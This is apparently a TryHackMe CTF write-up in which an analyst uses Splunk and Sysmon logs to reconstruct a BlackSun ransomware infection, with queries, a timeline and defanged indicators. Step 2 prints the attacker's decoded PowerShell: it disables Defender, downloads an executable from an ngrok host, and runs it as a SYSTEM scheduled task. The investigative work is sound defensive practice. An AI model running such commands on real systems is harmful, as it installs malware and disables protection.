
# Investigating a BlackSun Ransomware Attack with Splunk

**TryHackMe CTF writeup | Splunk + Sysmon logs | Scenario date: 16 May 2022**

## The scenario

A client reported that some files on Keegan's computer had a strange file extension and worried it was a ransomware attempt. As the SOC analyst, my job was to use Splunk to work out what happened on that machine.

The logs came from Sysmon, a Windows tool that records activity. Five of its event types did most of the work:
- **Event ID 1:** a program started
- **Event ID 3:** a network connection
- **Event ID 11:** a file was created
- **Event ID 22:** a DNS lookup
- **Event ID 23:** a file was deleted

## Setup: getting the data to show up

At first Splunk showed nothing, because its search defaults to the last 24 hours and these logs are from 2022. Setting the time range to **All time** fixed it. Splunk also displays times 7 hours behind UTC, while Sysmon's own `UtcTime` field is in UTC. All times below are UTC.

<img width="1852" height="818" alt="01-splunk-all-time-range" src="https://github.com/user-attachments/assets/3e066ab4-6e7f-4c61-b78b-8c669c735ce1" />

```spl
index=*

```

## Step 1: A suspicious command prompt

At 13:29:19, an administrator-level `cmd.exe` was opened under Keegan's account, started from the desktop (`explorer.exe`). That alone isn't suspicious, because admins open command prompts all the time. About 30 seconds later, though, it launched PowerShell with a long scrambled command:

```powershell
powershell.exe -exec bypass -enc UwBlAHQALQBNAHAAUAByAGUAZgBlAHIAZQBuAGMAZQAg...

```

`-enc` means the command is encoded, which hides what it does from anyone skimming the logs. `-exec bypass` switches off PowerShell's script restrictions. Both are common in attacks.

<img width="1849" height="496" alt="02-encoded-powershell-command" src="https://github.com/user-attachments/assets/7de26181-066a-4e14-acf1-d847b24681a7" />

```spl
index=* EventCode=1 Image="*powershell.exe" CommandLine="*-enc*"
| table _time Image CommandLine ParentImage User

```

## Step 2: Decoding the command

The encoded text is Base64 of UTF-16 text. Decoded (with the URL defanged so it can't be clicked), it reads:

```powershell
Set-MpPreference -DisableRealtimeMonitoring $true;
wget hxxp://886e-181-215-214-32[.]ngrok[.]io/OUTSTANDING_GUTTER.exe -OutFile C:\Windows\Temp\OUTSTANDING_GUTTER.exe;
SCHTASKS /Create /TN "OUTSTANDING_GUTTER.exe" /TR "C:\Windows\Temp\COUTSTANDING_GUTTER.exe" /SC ONEVENT /EC Application /MO *[System/EventID=777] /RU "SYSTEM" /f;
SCHTASKS /Run /TN "OUTSTANDING_GUTTER.exe"

```

In plain terms, it does four things:

1. Tries to turn off Windows Defender's real-time protection.
2. Downloads a program, `OUTSTANDING_GUTTER.exe`, from an ngrok address into `C:\Windows\Temp`. (`wget` is just PowerShell's nickname for its download command.)
3. Creates a scheduled task that runs the program as `SYSTEM`, the most powerful account on Windows.
4. Runs that task immediately.

The task path has an extra `C` (`COUTSTANDING_GUTTER.exe`), which looks like a typo. The malware ran anyway, and I couldn't explain why from the logs alone.

## Step 3: The same command, three times

The same encoded command ran three times, at 13:29:47, 13:31:59 and 13:33:28. Each run was followed by a `schtasks /Create` and a `schtasks /Run`.

At 13:30:47, Windows Defender (`MsMpEng.exe`) deleted the first downloaded copy of the program. That likely explains the repeats, though that's my reading of the timing and the logs can't show intent. Someone also opened the Task Scheduler window at 13:30:50, which could be the operator checking whether the task existed.

<img width="1854" height="441" alt="03-schtasks-create-system" src="https://github.com/user-attachments/assets/77f168ac-ec11-4af0-ad8f-3cc22ec57a27" />

```spl
index=* EventCode=1 Image="*schtasks.exe" CommandLine="*/Create*"
| table _time CommandLine ParentImage

```

## Step 4: The malware runs

At 13:34:23, the Windows Task Scheduler service (running inside `svchost.exe`) launched `OUTSTANDING_GUTTER.exe` as `NT AUTHORITY\SYSTEM`. Two details stood out:

* Its parent was `svchost.exe`, not PowerShell. The Task Scheduler starts the program, so the chain back to the attacker's commands is broken.
* The file had no company, description or product information at all, which real Windows programs normally have.

<img width="1852" height="340" alt="04-outstanding-gutter-execution" src="https://github.com/user-attachments/assets/bc6f5afc-8a2e-498b-88e5-3351c6ee71cd" />

```spl
index=* EventCode=1 Image="*OUTSTANDING_GUTTER.exe"
| table _time Image User ParentImage CommandLine

```

## Step 5: Calling home

One second later the malware looked up a hostname and started connecting out over port 443 (HTTPS), then repeated the connection once a minute. That steady heartbeat is called beaconing.

The DNS logs showed two different ngrok hostnames, and it's easy to mix them up:

* The delivery server (`886e-...`) was asked for by PowerShell, to download the malware.
* The command and control (C2) server (`9030-...`) was asked for by the malware itself, to receive orders.

The IP addresses behind the C2 name kept changing, but the hostname stayed the same. So this wasn't the attacker switching servers, and blocking a single IP wouldn't have been enough.

<img width="1854" height="354" alt="05-ngrok-dns-lookups" src="https://github.com/user-attachments/assets/7a793488-b583-456c-89be-65b537791d96" />

```spl
index=* EventCode=22 QueryName="*ngrok*"
| stats count by Image QueryName

```

## Step 6: Remote control and the ransomware script

At 13:36:46 the malware opened its own PowerShell window, and at 13:36:57 `whoami` ran, which is a typical first command for someone checking what account they have. Bursts of network traffic lined up with those commands, which suggests a person was controlling the machine remotely. The traffic is encrypted, so that conclusion comes from timing, not from reading the commands.

At 13:37:58, that PowerShell created `C:\Windows\Temp\script.ps1`. The file-created event doesn't include a hash, but the delete event (Event ID 23) at 13:39:32 did, and it also showed the same PowerShell process removing the file. The script was identified as `BlackSun.ps1`.

* **SHA256:** `E5429F2E44990B3D4E249C566FBF19741E671C0E40B809F87248D9EC9114BEF9`

<img width="1854" height="429" alt="06-script-ps1-create-delete-hash" src="https://github.com/user-attachments/assets/019cc385-72dd-4031-9a3b-a6137a2b38e7" />

```spl
index=* TargetFilename="*script.ps1"
| table _time EventCode Image TargetFilename Hashes

```

## Step 7: The ransomware runs

Between 13:38:54 and 13:39:32 the script did its work:

* **13:38:55:** `BlackSun.log` appeared. The script had started and was keeping a log.
* **13:39:06:** `net use` was run with administrator credentials against `192.168.10.167`. The DHCP registry entries showed that was Keegan's own machine, so the attacker connected to the computer it was already on.
* **13:39:09:** every file on the `C:` drive was listed into `BlackSun_TMPALL`, essentially a to-do list of files.
* **13:39:29:** `public.cert` appeared, most likely the attacker's public key.
* **13:39:30:** files ending in `.BlackSun` appeared in `C:\Users\keegan\Downloads\vasg6b0wmw029hd\`, along with the ransom note `BlackSun_README.txt`.
* **13:39:31:** an image, `C:\Users\Public\Pictures\blacksun.jpg`, was written. I took it to be the new wallpaper.
* **13:39:32:** `script.ps1` was deleted, which cleans up the evidence.

How the locking works: encryption scrambles a file so it can't be opened without a key. The script carries a public key that can lock files but not unlock them. Only the attacker holds the matching private key, which is what they would sell back to the victim. The `.BlackSun` extension is the odd extension the client noticed. The machine still worked because only files were locked, not the operating system.

<img width="1852" height="639" alt="07-blacksun-ransomware-artifacts" src="https://github.com/user-attachments/assets/9e4c2468-3f73-49a5-a278-100739851d79" />

```spl
index=* EventCode=11 TargetFilename="*BlackSun*"
| table _time Image TargetFilename
| sort _time

```

## Timeline (UTC)

* **13:29:19:** admin `cmd.exe` opened
* **13:29:47:** encoded PowerShell runs (round 1)
* **13:30:47:** Defender deletes the first copy of the malware
* **13:31:59 and 13:33:28:** the same command runs again (rounds 2 and 3)
* **13:34:23:** `OUTSTANDING_GUTTER.exe` runs as `SYSTEM`
* **13:34:25:** beaconing begins
* **13:36:46:** the malware opens its own PowerShell
* **13:37:58:** `script.ps1` is created
* **13:38:55:** `BlackSun.log` appears, the ransomware script is running
* **13:39:30:** files are locked and the ransom note is written
* **13:39:32:** `script.ps1` is deleted
* **13:40:34 and 13:45:35:** the malware is still contacting its C2 server

## What I still don't know

* How the attacker got access to the machine in the first place
* Where the administrator credentials came from
* How many files were locked in total, because I never counted the `.BlackSun` files
* Whether any data was stolen
* Whether the command to disable Defender actually worked

## Takeaways

* If a search comes back empty, check the time range first.
* Different Sysmon event IDs show different parts of the story, and hashes only appear in some of them (the delete event had one, the create event didn't).
* Decoding an encoded PowerShell command shows what the attacker actually intended.
* A file's name on disk (`script.ps1`) can hide what it really is (`BlackSun.ps1`).
* A program started by the Task Scheduler won't show PowerShell as its parent, so you have to follow the timing and the names.

## Indicators of compromise (defanged)

* `886e-181-215-214-32[.]ngrok[.]io` (delivery)
* `9030-181-215-214-32[.]ngrok[.]io` (command and control)
* `C:\Windows\Temp\OUTSTANDING_GUTTER.exe`
* `C:\Windows\Temp\script.ps1` (SHA256 above)
* `.BlackSun` file extension, `BlackSun_README.txt`, `blacksun.jpg`
* Scheduled task `OUTSTANDING_GUTTER.exe` running as `SYSTEM`


